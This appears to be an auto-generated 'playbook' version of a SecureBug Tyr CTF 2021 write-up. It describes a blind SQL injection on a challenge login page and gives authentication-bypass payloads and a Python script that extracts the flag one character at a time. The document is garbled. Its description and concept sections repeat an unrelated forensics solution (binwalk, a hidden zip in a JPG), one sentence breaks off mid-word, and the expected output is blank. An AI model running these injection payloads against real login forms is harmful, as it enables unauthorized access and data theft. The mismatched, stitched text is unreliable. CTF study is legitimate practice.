# SecureBug Tyr CTF 2021 Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F00DC53DD28F5CA`
> Repository: url/klefz-se-a510cd9f50
> Original path: https://klefz.se/2021/02/18/securebug-tyr-ctf-2021-write-up/
> Source: https://klefz.se/2021/02/18/securebug-tyr-ctf-2021-write-up/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Securebug Tyr CTF 2021 Write Up.html
**Difficulty:** 

## Description

Here we get a file called file.what. When we run file file.what all we get is that it contains data. Lets see what binwalk can find. Looks like we got a password protected zip file and even the password. When we unzip the extracted zip file using the password in the comment we get the file Article1.jpg, but we can’t view the image. Executing file Article1.jpg we find out that it’s a MS Word file. Opening the file in a Word-viewer we get a document which contains the flag.

## Concept

Here we get a file called file.what. When we run file file.what all we get is that it contains data. Lets see what binwalk can find. Looks like we got a password protected zip file and even the password. When we unzip the extracted zip file using the password in the comment we get the file Article1.jpg, but we can’t view the image. Executing file Article1.jpg we find out that it’s a MS Word file. Opening the file in a Word-viewer we get a document which contains the flag.

## Objective

Reproduce the documented solution for SecureBug Tyr CTF 2021 Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

python, file, binwalk, wireshark

## Phases

### exploitation: Solution

Here we have a administrator login page. None of the two parameters seem to be vulnerable to SQL injection, we only get the message *you FAlid to 3nt3r*. Taking a look at the source we can find a comment. Sending a POST request to */old-login* with uname=Admin&psw=' OR 1=1;-- returns *You did it!!*. And sending uname=Admin&psw=' OR 1=2;-- returns the *you FAlid to 3nt3r* message. Now we need to find out what SQL-server is being used. When we try uname=Admin&psw=' OR last_insert_rowid()=last_inse

```python
#!/usr/bin/env python3

import requests
import string

data = ''
idx = 1

while True:
    for char in string.printable:
        postData = {'uname': 'Admin', 'psw': "' OR (SELECT hex(substr(flaggedflag,"+str(idx)+",1)) FROM flag limit 1 offset 0) = hex('" + char + "');--"}
        r = requests.post('http://{target_ip}:3334/old-login', postData)
        if "You did it!!" in r.text:
            data += char
            print(data)
            break
    idx += 1
```

**Expected:** ...
<REDACTED_FLAG>

## Source

- Repository: `url/klefz-se-a510cd9f50`
- Path: `https://klefz.se/2021/02/18/securebug-tyr-ctf-2021-write-up/`
- Commit: ``
- URL: https://klefz.se/2021/02/18/securebug-tyr-ctf-2021-write-up/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
